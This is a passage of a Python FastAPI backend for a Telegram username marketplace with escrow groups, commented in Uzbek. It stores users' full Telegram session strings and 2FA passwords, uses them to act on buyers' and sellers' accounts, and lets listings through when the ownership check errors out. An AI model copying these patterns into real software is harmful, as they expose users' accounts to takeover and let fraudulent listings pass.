                    })

    return {"usernames": usernames}



# ── MARKETPLACE ────────────────────────────────
@app.get("/api/marketplace")
async def api_marketplace(init_data: str = "", sort: str = "newest", offset: int = 0):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    order_clause = "ORDER BY u.is_premium DESC, l.id DESC"
    if sort == "cheapest":
        order_clause = "ORDER BY u.is_premium DESC, l.price ASC"
    elif sort == "expensive":
        order_clause = "ORDER BY u.is_premium DESC, l.price DESC"
        
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute(f"""
                SELECT l.*, u.first_name as seller_name, u.username as seller_username, 
                       (CASE WHEN u.is_premium = 1 AND (u.premium_until IS NULL OR CAST(u.premium_until AS INTEGER) > CAST(strftime('%s','now') AS INTEGER)) THEN 1 ELSE 0 END) as is_premium
                FROM listings l INNER JOIN users u ON l.seller_id = u.telegram_id
                WHERE l.status='active' AND u.session_string IS NOT NULL AND u.session_string != '' {order_clause} LIMIT 20 OFFSET ?
            """, (offset,)) as c:
                rows = [dict(r) for r in await c.fetchall()]
        return rows
    except Exception as e:
        logger.error(f"Marketplace API xato: {e}")
        return []

@app.get("/api/marketplace/my")
async def api_marketplace_my(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    tid = user['id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM listings WHERE seller_id=? AND status != 'cancelled' ORDER BY id DESC", (tid,)) as c:
            return [dict(r) for r in await c.fetchall()]

@app.post("/api/marketplace/list")
async def api_marketplace_list(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    username = data.get('username','').strip().replace('@','')
    price = int(data.get('price', 0))
    LISTING_FEE = int(await get_setting("listing_price", 1000))
    
    is_private = 1 if data.get('is_private') else 0
    
    if not username or price < 1000:
        return {"ok": False, "error": "Username va narx to'g'ri kiriting (min 1,000 so'm)"}
    
    row = await get_user(tid)
    if not row or not row.get('session_string'):
        return {"ok": False, "error": "Avval akkauntingizni ulang"}
    if (row['balance'] or 0) < LISTING_FEE:
        return {"ok": False, "error": f"E'lon joylash narxi {LISTING_FEE:,} so'm. Balansingiz yetarli emas."}
    
    # Check if already listed
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT id FROM listings WHERE username=? AND status='active'", (username,)) as c:
            if await c.fetchone():
                return {"ok": False, "error": "Bu username allaqachon sotuvda"}

    # Verification: Check if seller actually owns the username on their connected Telethon account
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest
        
        tc = TelegramClient(StringSession(row['session_string']), API_ID, API_HASH)
        await tc.connect()
        try:
            me = await tc.get_me()
            has_uname = False
            if me and me.username and me.username.lower() == username.lower():
                has_uname = True
            else:
                # Birinchi: GetAdminedPublicChannelsRequest orqali tekshirish
                try:
                    req = GetAdminedPublicChannelsRequest(by_location=False, check_limit=False)
                    res = await tc(req)
                    for ch in res.chats:
                        if getattr(ch, 'username', '').lower() == username.lower():
                            has_uname = True
                            break
                except Exception:
                    pass
                # Fallback: Dialoglar orqali qidiramiz
                if not has_uname:
                    try:
                        async for dialog in tc.iter_dialogs():
                            if dialog.is_channel or dialog.is_group:
                                entity = dialog.entity
                                if getattr(entity, 'username', '').lower() == username.lower():
                                    has_uname = True
                                    break
                    except Exception:
                        pass
            if not has_uname:
                return {"ok": False, "error": f"❌ @{username} sizning ulangan Telegram akkauntingizda yoki kanallaringizda topilmadi!"}
        finally:
            await tc.disconnect()
    except Exception as verify_e:
        logger.warning(f"Ownership verify error for @{username}: {verify_e}")
    
    # 2FA paroli borligini tekshirish
    has_2fa = bool(row.get('tg_password'))
    
    is_auction = 1 if data.get('is_auction') else 0
    auction_ends_at = time.time() + 86400 if is_auction else 0
    
    if not await deduct_balance(tid, LISTING_FEE):
        return {"ok": False, "error": f"E'lon joylash narxi {LISTING_FEE:,} so'm. Balansingiz yetarli emas."}
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute("INSERT INTO listings (seller_id, username, price, is_auction, current_bid, auction_ends_at) VALUES (?,?,?,?,?,?)", 
                         (tid, username, price, is_auction, price if is_auction else 0, auction_ends_at))
        new_listing_id = cur.lastrowid
        await db.commit()
        
        # 1. AUTO-BROADCAST TO TELEGRAM MARKETPLACE CHANNEL (user_market)
        mkt_channel = await get_setting("marketplace_channel_id", "0")
        if mkt_channel and mkt_channel != "0":
            try:
                # Username bo'lsa @ qo'shamiz
                target_chan = mkt_channel.strip()
                if "t.me/" in target_chan:
                    target_chan = target_chan.split("t.me/")[-1].strip().replace("/", "")
                if not target_chan.startswith("-100") and not target_chan.startswith("@"):
                    target_chan = f"@{target_chan}"

                bot_username = await get_cached_bot_username()
                
                # Direct Listing Link: Telegram Mini App startapp parametri
                # Bot username bilan to'g'ri Mini App havolasi
                app_link = f"https://t.me/{bot_username}/app?startapp=listing_{new_listing_id}"
                
                type_tag = "⚡ AUKSION (24 Soat)" if is_auction else "🏷 SOTUVDA"
                price_text = f"<b>{price:,} so'm</b> (Boshlang'ich narx)" if is_auction else f"<b>{price:,} so'm</b>"
                
                post_text = (
                    f"🔥 <b>YANGI USERNAME BOZORGA CHIQARILDI!</b>\n\n"
                    f"📌 <b>Turi:</b> {type_tag}\n"
                    f"💎 <b>Username:</b> @{username}\n"
                    f"💰 <b>Narxi:</b> {price_text}\n"
                    f"👤 <b>Sotuvchi:</b> {user.get('first_name','Foydalanuvchi')}\n\n"
                    f"⚡ <i>Ushbu nomni band qilish yoki auksionda qatnashish uchun quyidagi tugmani bosing:</i>"
                )
                m_markup = InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🛒 E'lonni ko'rish & Sotib olish", url=f"https://t.me/{bot_username}?start=listing_{new_listing_id}")]
                ])
                sent_msg = await bot.send_message(target_chan, post_text, reply_markup=m_markup, parse_mode="HTML")
                if sent_msg:
                    await db.execute(
                        "UPDATE listings SET channel_id=?, telegram_message_id=? WHERE id=?",
                        (str(target_chan), sent_msg.message_id, new_listing_id)
                    )
                    await db.commit()
            except Exception as e:
                logger.error(f"Marketplace channel broadcast xato ({mkt_channel}): {e}")

        # 2. KALIT SO'Z OBUNACHILARIGA XABAR — yangi username ularning kalit so'ziga mos kelsa
        try:
            db.row_factory = aiosqlite.Row
            async with db.execute(
                "SELECT DISTINCT user_id FROM keyword_subscriptions WHERE ? LIKE '%' || keyword || '%'",
                (username.lower(),)
            ) as c:
                subs = await c.fetchall()
            for sub in subs:
                sub_uid = sub['user_id']
                if sub_uid == tid:
                    continue  # Sotuvchining o'ziga xabar yubormaymiz
                try:
                    await bot.send_message(
                        sub_uid,
                        f"🔔 <b>Xushxabar!</b>\n\nSiz poylagan so'zga mos <b>@{username}</b> bozorda sotuvga chiqdi!\nNarxi: <b>{price:,} so'm</b>",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
        except Exception as ke:
            logger.warning(f"Keyword subscription notify xato: {ke}")

    return {"ok": True, "warning": None if has_2fa else "2FA"}


async def update_channel_listing_post(listing_id: int, status: str = 'sold'):
    """
    E'lon sotilganda: kanaldagi post 'SOTILDI' ga o'zgardi va DB dagi xabar ID o'chiriladi.
    E'lon bekor qilinganda: kanaldagi post to'liq o'chiriladi.
    """
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute("SELECT * FROM listings WHERE id=?", (listing_id,)) as c:
                listing = await c.fetchone()
                
        if not listing or not listing['channel_id'] or not listing['telegram_message_id']:
            return

        if status == 'sold':
            sold_text = (
                f"✅ <b>USHBU USERNAME SOTILDI!</b>\n\n"
                f"💎 <b>Username:</b> <code>@{listing['username']}</code>\n"
                f"💰 <b>Sotilgan narx:</b> <b>{listing['price']:,} so'm</b>\n\n"
                f"🎉 <i>Ushbu e'lon muvaffaqiyatli yakunlandi va egasini topdi.</i>"
            )
            sold_markup = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="✅ SOTILDI", callback_data="none")]
            ])
            await bot.edit_message_text(
                chat_id=listing['channel_id'],
                message_id=listing['telegram_message_id'],
                text=sold_text,
                reply_markup=sold_markup,
                parse_mode="HTML"
            )
        elif status == 'cancelled':
            # Bekor qilinganda postni kanaldan batamom o'chiramiz
            try:
                await bot.delete_message(
                    chat_id=listing['channel_id'],
                    message_id=listing['telegram_message_id']
                )
            except Exception as del_err:
                logger.warning(f"Kanal postini o'chirishda xato: {del_err}")

        # Database uchun keraksiz ma'lumot ko'payib ketmasligi uchun id larni tozalaymiz
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute(
                "UPDATE listings SET channel_id=NULL, telegram_message_id=NULL WHERE id=?",
                (listing_id,)
            )
            await db.commit()

    except Exception as e:
        logger.error(f"update_channel_listing_post error for listing {listing_id}: {e}")


@app.post("/api/marketplace/cancel")
async def api_marketplace_cancel(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    listing_id = data.get('listing_id')
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT seller_id FROM listings WHERE id=?", (listing_id,)) as c:
            row = await c.fetchone()
        if not row or row[0] != tid:
            return {"ok": False, "error": "Ruxsat yo'q"}
        await db.execute("UPDATE listings SET status='cancelled' WHERE id=?", (listing_id,))
        await db.commit()
    asyncio.create_task(update_channel_listing_post(listing_id, 'cancelled'))
    return {"ok": True}

@app.get("/api/marketplace/{listing_id}")
async def api_marketplace_get(listing_id: int, init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("""
            SELECT l.*, u.first_name as seller_name, u.username as seller_username
            FROM listings l LEFT JOIN users u ON l.seller_id = u.telegram_id
            WHERE l.id=? AND l.status='active'
        """, (listing_id,)) as c:
            row = await c.fetchone()
            if row: return dict(row)
            raise HTTPException(404)

@app.post("/api/marketplace/buy")
async def api_marketplace_buy(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    listing_id = int(data.get('listing_id', 0))
    
    buyer = await get_user(tid)
    if not buyer:
        return {"ok": False, "error": "Foydalanuvchi topilmadi"}
    if not buyer.get('session_string'):
        return {"ok": False, "error": "Avval Akkaunt bo'limida Telegram akkauntingizni ulang!"}
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # E'lonni olish
        async with db.execute("SELECT * FROM listings WHERE id=?", (listing_id,)) as c:
            listing = await c.fetchone()
        if not listing:
            return {"ok": False, "error": "E'lon topilmadi"}
            
        if listing['status'] == 'transferring':
            return {
                "ok": False,
                "error": "⚠️ Ushbu username ayni damda o'tkazish jarayonida yoki Garant kelishuvida. Agar 1 soat ichida bitim yakunlanmasa, u qayta sotuvga chiqadi va balansingizdan pul yechilmaydi."
            }
        elif listing['status'] != 'active':
            return {"ok": False, "error": "E'lon allaqachon sotilgan yoki faol emas."}

        if listing['seller_id'] == tid:
            return {"ok": False, "error": "O'z e'loningizni sotib ololmaysiz"}
        
        price = int(listing['price'])
        buyer_balance = int(buyer.get('balance', 0))
        
        # Balansni tekshirish
        if buyer_balance < price:
            return {
                "ok": False, 
                "error": f"Balansingiz yetarli emas! Kerak: {price:,} so'm, Mavjud: {buyer_balance:,} so'm"
            }
        

        username = listing['username']
        seller_id = listing['seller_id']

        # Komissiya hisoblash (Premium: 5%, Oddiy: 10%)
        seller_user = await get_user(seller_id)
        is_premium_seller = seller_user.get('is_premium', 0) if seller_user else 0
        fee_percent = 0.05 if is_premium_seller else 0.10
        seller_net = int(price * (1 - fee_percent))

        # ── ATOMIK TRANZAKSIYA (Race condition himoyasi) ──────────────────
        # 1. Balansi yetarli BO'LGANDAGINA yechamiz (ikki so'rov o'rtasida pul sarflanib qolmasin)
        cur = await db.execute(
            "UPDATE users SET balance = balance - ? WHERE telegram_id = ? AND balance >= ?",
            (price, tid, price)
        )
        if cur.rowcount == 0:
            return {"ok": False, "error": f"Balansingiz yetarli emas! Kerak: {price:,} so'm"}

        # 2. E'lonni atomik 'transferring' qilamiz — bir vaqtda ikki xaridor sotib ololmasin
        cur2 = await db.execute(
            "UPDATE listings SET status='transferring' WHERE id=? AND status='active'",
            (listing_id,)
        )
        if cur2.rowcount == 0:
            # Boshqa xaridor bir zumda sotib oldi — pulni qaytaramiz
            await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (price, tid))
            await db.commit()
            return {"ok": False, "error": "E'lon allaqachon sotilmoqda yoki sotilgan. Pul balansingizga qaytarildi."}

        # 3. Tarix (status 'pending' qilinadi, chunki transfer hali yakunlanmagan)
        await db.execute(
            "INSERT INTO listing_orders (listing_id, buyer_id, expected_amount, status) VALUES (?,?,?,'pending')",
            (listing_id, tid, price)
        )
        await db.commit()

    
    # Username transfer fonda boshlanadi
    asyncio.create_task(transfer_username(bot, seller_id, tid, username))
    
    return {
        "ok": True, 
        "username": username,
        "price": price,
        "message": f"✅ @{username} muvaffaqiyatli sotib olindi! Username akkauntingizga o'tkazilmoqda..."
    }

@app.post("/api/marketplace/buy_via_admin")
async def api_marketplace_buy_via_admin(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    listing_id = int(data.get('listing_id', 0))
    
    buyer = await get_user(tid)
    if not buyer:
        return {"ok": False, "error": "Foydalanuvchi topilmadi"}
    if not buyer.get('session_string'):
        return {"ok": False, "error": "Avval Akkaunt bo'limida Telegram akkauntingizni ulang!"}
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # E'lonni olish
        async with db.execute("SELECT * FROM listings WHERE id=?", (listing_id,)) as c:
            listing = await c.fetchone()
        if not listing:
            return {"ok": False, "error": "E'lon topilmadi"}
            
        if listing['status'] == 'transferring':
            return {
                "ok": False,
                "error": "⚠️ Ushbu username ayni damda o'tkazish jarayonida yoki Garant kelishuvida. Agar 1 soat ichida bitim yakunlanmasa, u qayta sotuvga chiqadi va balansingizdan pul yechilmaydi."
            }
        elif listing['status'] != 'active':
            return {"ok": False, "error": "E'lon allaqachon sotilgan yoki faol emas."}

        if listing['seller_id'] == tid:
            return {"ok": False, "error": "O'z e'loningizni sotib ololmaysiz"}
        
        price = int(listing['price'])
        buyer_balance = int(buyer.get('balance', 0))
        
        # Balansni tekshirish
        if buyer_balance < price:
            return {
                "ok": False, 
                "error": f"Balansingiz yetarli emas! Kerak: {price:,} so'm, Mavjud: {buyer_balance:,} so'm"
            }
        
        username = listing['username']
        seller_id = listing['seller_id']

        # ── ATOMIK TRANZAKSIYA ──────────────────
        # 1. Xaridor balansidan pulni yechamiz (Garant hisobi uchun botda ushlab turiladi)
        cur = await db.execute(
            "UPDATE users SET balance = balance - ? WHERE telegram_id = ? AND balance >= ?",
            (price, tid, price)
        )
        if cur.rowcount == 0:
            return {"ok": False, "error": f"Balansingiz yetarli emas! Kerak: {price:,} so'm"}

        # 2. E'lonni 'transferring' qilamiz
        cur2 = await db.execute(
            "UPDATE listings SET status='transferring' WHERE id=? AND status='active'",
            (listing_id,)
        )
        if cur2.rowcount == 0:
            await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (price, tid))
            await db.commit()
            return {"ok": False, "error": "E'lon allaqachon sotilmoqda yoki sotilgan. Pul balansingizga qaytarildi."}

        # 3. Buyurtma yaratamiz (status='pending_admin')
        await db.execute(
            "INSERT INTO listing_orders (listing_id, buyer_id, expected_amount, status) VALUES (?,?,?,'pending_admin')",
            (listing_id, tid, price)
        )
        await db.commit()

    # (Kanal postini "SOTILDI" holatiga faqat bitim yakunlangandagina o'tkazamiz)

    # 5. Garant guruhini ADMIN akkauntidan yaratish
    # (Admin — real foydalanuvchi, guruh ochishda hech qanday cheklov yo'q)
    group_chat_id = None
    invite_link = None

    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.messages import CreateChatRequest, ExportChatInviteRequest

    # Xaridor va sotuvchi ma'lumotlarini dastlabki qismda olamiz (keyinchalik foydalanish uchun)
    try:
        seller_user = await get_user(seller_id)
        buyer_user = await get_user(tid)
        seller_name = (seller_user or {}).get('first_name', '') or ''
        seller_uname = (seller_user or {}).get('username', '') or ''
        buyer_name = (buyer_user or {}).get('first_name', '') or ''
        buyer_uname = (buyer_user or {}).get('username', '') or ''
    except Exception:
        seller_name = seller_uname = buyer_name = buyer_uname = ''

    seller_mention = f"@{seller_uname}" if seller_uname else f"<a href='tg://user?id={seller_id}'>{seller_name or 'Sotuvchi'}</a>"
    buyer_mention  = f"@{buyer_uname}"  if buyer_uname  else f"<a href='tg://user?id={tid}'>{buyer_name or 'Xaridor'}</a>"

    admin_client = None
    admin_client_is_stealth = False

    try:
        # Admin ID va sessiyasini aniqlaymiz
        if not ADMIN_IDS:
            raise Exception("ADMIN_IDS bo'sh — .env faylida ADMIN_IDS ni to'ldiring.")

        main_admin_id = ADMIN_IDS[0]

        # Admin stealth client mavjudmi?
        admin_client = stealth_clients.get(main_admin_id)
        admin_client_is_stealth = admin_client is not None

        if not admin_client:
            # DB'dan admin sessiyasini olamiz
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db:
                _db.row_factory = aiosqlite.Row
                async with _db.execute(
                    "SELECT session_string FROM users WHERE telegram_id=?", (main_admin_id,)
                ) as _cur:
                    admin_row = await _cur.fetchone()

            if not admin_row or not admin_row['session_string']:
                raise Exception(f"Admin ({main_admin_id}) ning sessiyasi DB'da topilmadi. Admin avval login qilishi kerak.")

            admin_client = TelegramClient(StringSession(admin_row['session_string']), API_ID, API_HASH)
            await admin_client.connect()

        # Guruhga qo'shiladigan foydalanuvchilar — kamida sotuvchi bo'lishi kerak
        seller_input = None
        buyer_input = None

        try:
            seller_input = await admin_client.get_input_entity(seller_id)
        except Exception as e:
            logger.warning(f"Garant: Sotuvchi ({seller_id}) input entity topilmadi: {e}")

        try:
            buyer_input = await admin_client.get_input_entity(tid)
        except Exception as e:
            logger.warning(f"Garant: Xaridor ({tid}) input entity topilmadi: {e}")

        # CreateChatRequest uchun kamida 1 ta foydalanuvchi kerak
        # Avval faqat sotuvchi bilan guruh ochamiz, xaridorni keyinroq qo'shamiz
        initial_users = []
        if seller_input:
            initial_users.append(seller_input)
        if buyer_input and not seller_input:
            initial_users.append(buyer_input)  # fallback

        if not initial_users:
            raise Exception("Guruh uchun hech qanday foydalanuvchi topilmadi (sotuvchi ham, xaridor ham).")

        # Admin guruh yaratadi (CreateChatRequest — asosiy guruh, oddiy chat)
        res = await admin_client(CreateChatRequest(
            users=initial_users,
            title=f"🤝 Garant: @{username}"
        ))
        logger.info(f"Garant: CreateChatRequest natijasi: {type(res).__name__}")

        # Chat entityni olamiz — barcha holatlarga qarshi mustahkam parsing
        chat = None
        try:
            if hasattr(res, 'chats') and res.chats:
                chat = res.chats[0]
            elif hasattr(res, 'updates') and isinstance(res.updates, list):
                for u in res.updates:
                    if hasattr(u, 'chats') and isinstance(u.chats, list) and u.chats:
                        chat = u.chats[0]
                        break
        except TypeError as te:
            logger.warning(f"Garant: res dan chat ajratishda xato: {te}")

        if not chat:
            # Fallback: oxirgi dialoglardan qidiramiz
            try:
                dialogs = await admin_client.get_dialogs(limit=10)
                for d in dialogs:
                    if d.name and "Garant" in d.name and username in d.name:
                        chat = d.entity
                        break
            except Exception as de:
                logger.error(f"Garant fallback dialog search: {de}")

        if not chat:
            raise Exception("Guruh yaratildi lekin chat entity topilmadi.")

        # Oddiy guruh (basic chat) uchun Aiogram chat ID = -abs(chat.id)
        # chat.id Telethon dan musbat keladi, Aiogram uchun manfiy bo'lishi kerak
        raw_chat_id = chat.id
        group_chat_id = -abs(int(raw_chat_id))
        logger.info(f"Garant: Guruh yaratildi, raw_id={raw_chat_id}, group_chat_id={group_chat_id}")

        # Invite link olish — get_input_entity(chat) → InputPeerChat (to'g'ri tur)
        try:
            chat_peer = await admin_client.get_input_entity(chat)
            invite_res = await admin_client(ExportChatInviteRequest(peer=chat_peer))
            invite_link = (
                getattr(invite_res, 'link', None) or
                getattr(getattr(invite_res, 'invite', None), 'link', None)
            )
        except Exception as ie:
            logger.error(f"Garant invite link error: {ie}")

        # *** Botni guruhga qo'shamiz va admin qilamiz ***
        try:
            from telethon.tl.functions.messages import AddChatUserRequest
            from telethon.tl.functions.messages import EditChatAdminRequest

            bot_username = await get_cached_bot_username()
            # get_input_entity → InputUser (AddChatUserRequest talabi)
            bot_input = await admin_client.get_input_entity(bot_username)

            # Botni guruhga qo'shamiz
            await admin_client(AddChatUserRequest(
                chat_id=abs(raw_chat_id),   # basic chat uchun musbat ID
                user_id=bot_input,
                fwd_limit=50
            ))
            # Botga admin huquqi beramiz (xabar yuborish, pin, o'chirish uchun)
            await admin_client(EditChatAdminRequest(
                chat_id=abs(raw_chat_id),   # basic chat uchun musbat ID
                user_id=bot_input,
                is_admin=True
            ))
            logger.info(f"Garant: Bot @{bot_username} guruhga admin sifatida qo'shildi.")
        except Exception as be:
            logger.warning(f"Garant: Botni guruhga qo'shib bo'lmadi: {be}")

        # *** XABARDAN OLDIN: Xaridorni to'g'ridan-to'g'ri guruhga qo'shamiz ***
        # Bu juda muhim! Xaridor xabar yuborilgunga qadar guruhda bo'lishi kerak,
        # aks holda invite link orqali kirganda eski xabarlarni ko'rmaydi.
        if buyer_input:
            try:
                from telethon.tl.functions.messages import AddChatUserRequest as _AddBuyer
                await admin_client(_AddBuyer(
                    chat_id=abs(raw_chat_id),
                    user_id=buyer_input,
                    fwd_limit=50
                ))
                logger.info(f"Garant: Xaridor ({tid}) guruhga to'g'ridan-to'g'ri qo'shildi ✅")
            except Exception as buyer_add_err:
                logger.warning(f"Garant: Xaridorni ({tid}) guruhga qo'shib bo'lmadi: {buyer_add_err}. Invite link yuboriladi.")

        # *** Admin akkauntidan guruhga chiroyli va mukammal yo'riqnomani yuboramiz va pin qilamiz ***
        try:
            # Username joylashgan joyni (Kanal/Profil) aniqlaymiz
            username_location = "Profil/Kanal"
            try:
                entity = await admin_client.get_entity(username)
                from telethon.tl.types import Channel, User
                if isinstance(entity, Channel):
                    if entity.broadcast:
                        username_location = f"📢 Kanal (Nomi: <b>{entity.title}</b>)"
                    else:
                        username_location = f"👥 Guruh (Nomi: <b>{entity.title}</b>)"
                elif isinstance(entity, User):
                    username_location = f"👤 Profil (Foydalanuvchi: <b>{entity.first_name}</b>)"
            except Exception:
                username_location = f"Obyekt: @{username}"

            msg_escrow = (
                f"🤝 <b>Assalomu alaykum! Garant kelishuvi boshlandi.</b>\n\n"
                f"👤 <b>Sotuvchi:</b> {seller_mention}\n"
                f"👤 <b>Xaridor:</b> {buyer_mention}\n\n"
                f"💵 <b>Bitim summasi:</b> <code>{price:,} so'm</code> (Xaridor balansi yechib olindi va bot garant hisobida xavfsiz muzlatildi 🔒)\n"
                f"🔤 <b>Username:</b> @{username}\n"
                f"📍 <b>Hozirgi joylashuvi:</b> {username_location}\n\n"
                f"🚨 <b>SOTUVCHI UCHUN KO'RSATMA:</b>\n"
                f"Iltimos, <b>@{username}</b> nomini ushbu guruhdagi xaridor {buyer_mention} ga o'tkazib bering. "
                f"O'tkazib bo'lgach, guruhga <code>o'tkazdim</code> (yoki <code>otkazdim</code>) deb yozing.\n\n"
                f"📥 <b>XARIDOR UCHUN KO'RSATMA:</b>\n"
                f"Sotuvchi username'ni o'tkazib berganidan so'ng, uni o'z profilingiz yoki kanalingizga qabul qilib oling va guruhga <code>oldim</code> deb yozing.\n\n"
                f"⚠️ <b>Bitim qoidalari:</b>\n"
                f"Har ikki tomon ham tasdiqlagach, pul avtomatik ravishda sotuvchining balansiga o'tkaziladi. "
                f"Ushbu guruh 1 soatdan so'ng avtomatik ravishda o'chiriladi va bitim bekor qilinadi."
            )
            
            # Xabarni yuboramiz va pin qilamiz
            sent_msg = await admin_client.send_message(chat, msg_escrow, parse_mode='html')
            try:
                await admin_client.pin_message(chat, sent_msg)
            except Exception as pin_e:
                logger.warning(f"Garant: Xabarni pin qilib bo'lmadi: {pin_e}")

            logger.info("Garant: Admin akkauntidan guruhga birinchi xabar yuborildi va pin qilindi.")
        except Exception as e_msg:
            logger.error(f"Garant group message sending via admin error: {e_msg}")
            
        # *** Xaridor va Sotuvchi akkauntiga kirib guruhni qadab qo'yamiz (Pin chat) ***
        from telethon.tl.functions.messages import ToggleDialogPinRequest
        
        seller_session = (seller_user or {}).get('session_string')
        if seller_session:
            try:
                seller_client = TelegramClient(StringSession(seller_session), API_ID, API_HASH)
                await seller_client.connect()
                await seller_client(ToggleDialogPinRequest(peer=chat, pinned=True))
                await seller_client.disconnect()
            except Exception as e:
                logger.warning(f"Garant: Sotuvchi uchun guruhni pin qilib bo'lmadi: {e}")

        buyer_session = (buyer_user or {}).get('session_string')
        if buyer_session:
            try:
                buyer_client = TelegramClient(StringSession(buyer_session), API_ID, API_HASH)
                await buyer_client.connect()
                await buyer_client(ToggleDialogPinRequest(peer=chat, pinned=True))
                await buyer_client.disconnect()
            except Exception as e:
                logger.warning(f"Garant: Xaridor uchun guruhni pin qilib bo'lmadi: {e}")

    except Exception as ge:
        import traceback as _tb
        logger.error(f"Garant group creation error: {type(ge).__name__}: {ge}\n{_tb.format_exc()}")
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (price, tid))
            await db.execute("UPDATE listings SET status='active' WHERE id=?", (listing_id,))
            await db.execute("DELETE FROM listing_orders WHERE listing_id=? AND buyer_id=? AND status='pending_admin'", (listing_id, tid))
            await db.commit()
        err_detail = str(ge)[:150] if str(ge) else type(ge).__name__
        return {"ok": False, "error": f"Garant guruhini yaratishda xatolik: {type(ge).__name__}: {err_detail}. Balans qaytarildi."}
    finally:
        if admin_client and not admin_client_is_stealth:
            try:
                await admin_client.disconnect()
            except Exception:
                pass

    # 6. Ma'lumotlar bazasida saqlash
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        seller_user_db = await get_user(seller_id)
        is_premium_seller = (seller_user_db or {}).get('is_premium', 0)
        fee_percent = 0.05 if is_premium_seller else 0.10
        seller_net = int(price * (1 - fee_percent))

        await db.execute("""
            INSERT INTO garant_groups (listing_id, group_chat_id, buyer_id, seller_id, username, price, seller_net, created_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """, (listing_id, group_chat_id, tid, seller_id, username, price, seller_net, time.time()))
        await db.commit()

    # 6b. Username o'tkazilishini darhol monitoring qilishni boshlash
    if group_chat_id and group_chat_id not in active_garant_verifiers:
        verify_task = asyncio.create_task(
            verify_username_transfer(
                bot, group_chat_id, tid, seller_id,
                username, listing_id, price, seller_net
            )
        )
        active_garant_verifiers[group_chat_id] = verify_task
        logger.info(f"Garant: verify_username_transfer task boshlandi (group_chat_id={group_chat_id})")

    # 8. Sotuvchiga shaxsiy xabar
    try:
        seller_private = (
            f"🔔 <b>Sizning e'loningiz sotildi (Admin/Garant orqali)!</b>\n\n"
            f"🔤 Username: <b>@{username}</b>\n"
            f"💵 Narxi: <b>{price:,} so'm</b>\n\n"
            f"🤝 Bitimni xavfsiz yakunlash uchun maxsus guruh tashkil etildi.\n"
            f"Iltimos, guruhga a'zo bo'ling va username'ni o'tkazib bering." +
            (f"\n👉 <a href='{invite_link}'>Guruhga kirish</a>" if invite_link else "")
        )
        await bot.send_message(seller_id, seller_private, parse_mode="HTML")
    except Exception as e:
        logger.error(f"Failed to notify seller private: {e}")

    # 9. Adminga shaxsiy xabar
    try:
        admin_private = (
            f"🚨 <b>Yangi Garant bitimi!</b>\n\n"
            f"🔤 Username: <b>@{username}</b>\n"
            f"👤 Sotuvchi: {seller_mention}\n"
            f"👤 Xaridor: {buyer_mention}\n"
            f"💵 Narxi: <b>{price:,} so'm</b>\n"
            f"🏦 Guruh ID: <code>{group_chat_id}</code>" +
            (f"\n👉 <a href='{invite_link}'>Guruhga kirish (Garant)</a>" if invite_link else "")
        )
        for admin_id in ADMIN_IDS:
            try:
                await bot.send_message(admin_id, admin_private, parse_mode="HTML")
            except Exception as e:
                logger.warning(f"Admin {admin_id} ga xabar yuborilmadi: {e}")
    except Exception as e:
        logger.error(f"Failed to notify admins private: {e}")

    return {
        "ok": True,
        "username": username,
        "price": price,
        "message": "Garant guruhi muvaffaqiyatli yaratildi!",
        "redirect_url": invite_link
    }

# ── TOP LISTINGS & USERNAME CHECKER ─────────────
@app.get("/api/marketplace/top")
async def api_marketplace_top(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("""
            SELECT l.*, u.first_name as seller_name, u.username as seller_username,
                   (CASE WHEN u.is_premium = 1 AND (u.premium_until IS NULL OR CAST(u.premium_until AS INTEGER) > CAST(strftime('%s','now') AS INTEGER)) THEN 1 ELSE 0 END) as is_premium
            FROM listings l LEFT JOIN users u ON l.seller_id = u.telegram_id
            WHERE l.status='active' AND u.is_premium=1
            ORDER BY l.id DESC LIMIT 10
        """) as c:
            rows = [dict(r) for r in await c.fetchall()]
            if not rows:
                async with db.execute("""
                    SELECT l.*, u.first_name as seller_name, u.username as seller_username, 0 as is_premium
